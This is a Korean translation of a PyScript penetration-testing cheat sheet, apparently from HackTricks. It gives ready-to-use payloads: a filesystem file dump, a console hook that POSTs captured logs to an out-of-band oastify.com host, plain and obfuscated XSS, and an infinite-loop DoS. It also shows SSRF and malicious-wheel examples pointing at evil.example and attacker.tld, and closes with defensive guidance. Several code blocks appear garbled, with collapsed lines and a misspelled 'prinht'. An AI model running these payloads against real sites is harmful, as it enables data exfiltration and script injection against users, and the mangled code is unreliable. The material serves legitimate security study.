# PyScript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>PyScript 침투 테스트 가이드

PyScript는 Python을 HTML에 통합하여 HTML과 함께 사용할 수 있도록 개발된 새로운 프레임워크입니다. 이 치트 시트에서는 침투 테스트에 PyScript를 사용하는 방법을 살펴봅니다.

### <span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>Emscripten 가상 메모리 파일 시스템에서 파일 덤프/가져오기:

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
코드:

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

Result:

![PyScript 침투 테스트 가이드 - Emscripten 가상 메모리 파일 시스템에서 파일 덤프/가져오기: = fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[Emscripten 가상 메모리 파일 시스템의 대역 외(OOB) 데이터 유출(콘솔 모니터링)](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
코드:

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

Result:

![Emscripten 가상 메모리 파일 시스템에서 파일 덤프/가져오기 - Emscripten 가상 메모리 파일 시스템의 대역 외(OOB) 데이터 유출(콘솔 모니터링): 사이트 간 스크립팅...](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>사이트 간 스크립팅(일반)

Code:

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

Result:

![Emscripten 가상 메모리 파일 시스템의 대역 외(OOB) 데이터 유출(콘솔 모니터링) - 사이트 간 스크립팅(일반): 사이트 간 스크립팅(Python 난독화)](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>사이트 간 스크립팅(Python 난독화)

Code:

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

Result:

![사이트 간 스크립팅(일반) - 사이트 간 스크립팅(Python 난독화): print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>사이트 간 스크립팅(JavaScript 난독화)

Code:

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

Result:

![사이트 간 스크립팅(Python 난독화) - 사이트 간 스크립팅(JavaScript 난독화): DoS 공격(무한 루프)](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>DoS 공격(무한 루프)

Code:

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

Result:

![사이트 간 스크립팅(JavaScript 난독화) - DoS 공격(무한 루프):...](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>새로운 취약점 및 기법(2023~2025)

### <span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>제어되지 않는 리디렉션을 통한 서버 측 요청 위조(CVE-2025-50182)

`urllib3 >= 2.2.0, < 2.5.0` Pyodide의 브라우저 전송과 함께 사용하면 `redirect` 및 `retries` 요청 매개변수를 무시합니다. 공격자가 대상 URL에 영향을 줄 수 있다면, 코드가 urllib3에 리디렉션을 비활성화하도록 요청하더라도 도메인 간 리디렉션을 따라갈 수 있어 SSRF 방어가 약화될 수 있습니다.<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

Node.js에서는 `urllib3 >= 2.5.0`로 업그레이드하되, 브라우저에서 리디렉션을 비활성화하는 데 urllib3에 의존하지 마세요. 대신 요청을 보내기 전에 대상이 유효한지 확인하거나 허용 목록에 있는지 검증하세요.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>임의의 패키지 로드 및 공급망 공격

PyScript의 Pyodide 구성은 `packages`에서 임의의 wheel URL을 허용합니다. 공격자가 해당 구성을 수정하거나 삽입할 수 있다면, 이후의 import로 피해자의 브라우저에서 공격자가 제어하는 Python 코드가 실행될 수 있습니다.<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide는 패키지를 WebAssembly로 빌드하지 않아도 임의의 URL에서 순수 Python 휠을 설치할 수 있습니다.<sup>[[6]](#references)</sup> 이 설정은 개발자가 관리하고, 정확한 패키지 이름이나 URL을 허용 목록에 추가하며, 빌드 또는 배포 중에 원격 휠의 다이제스트를 확인하세요.

### <span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>출력 새니타이징 변경 사항(2023년 이후)

* 레거시 예제에서 사용된 2022.05.1 구현에서는 `print()`가 HTML 이스케이프 없이 `text/plain` 출력을 기록하므로 XSS에 취약합니다.<sup>[[8]](#references)</sup>
* 현재 `display()` 도우미는 일반 문자열의 HTML을 기본적으로 **이스케이프합니다** . 원시 마크업은 `pyscript.HTML()`로 감싸야 합니다.<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

신뢰할 수 없는 입력에는 `display()`를 사용하고 신뢰할 수 없는 문자열을 `HTML()`에 전달하지 마세요.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="defensive-best-practices"></span>보안 모범 사례

* **패키지를 최신 상태로 유지** – Node.js에서는 `urllib3 >= 2.5.0`를 사용하고 브라우저 리디렉션에 관한 가정은 별도로 검토하세요.<sup>[[4]](#references)</sup>
* **패키지 소스 제한** – PyPI 패키지 이름이나 신뢰할 수 있는 정확한 URL을 허용 목록에 추가하고, 빌드 또는 배포 중에 원격 휠의 다이제스트를 확인하세요.<sup>[[5]](#references)[[6]](#references)</sup>
* **콘텐츠 보안 정책 강화** – 인라인 JavaScript를 차단하여 (`script-src 'self' 'sha256-…'`) 삽입된 `<script>` 블록이 실행되지 않도록 하세요.
* **사용자가 제공한 `<py-script>` / `<script type="py">` 태그 차단** – HTML을 다른 사용자에게 다시 표시하기 전에 서버에서 새니타이징하세요.
* **워커 격리** – 워커에서 DOM에 동기적으로 접근할 필요가 없다면 `sync_main_only` 플래그를 활성화하여 `SharedArrayBuffer`와 이에 따른 CORS 헤더 요구 사항을 피하세요.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [PyScript 기본 제공 기능 문서 – `display` 및 `HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy - 취약점 연쇄 공격의 기술(PyScript)](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [urllib3 보안 권고 – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [PyScript 설정 문서 – 패키지 및 `sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – 패키지 로드](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [PyScript 2022.05.1 `pyscript.py` 구현](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
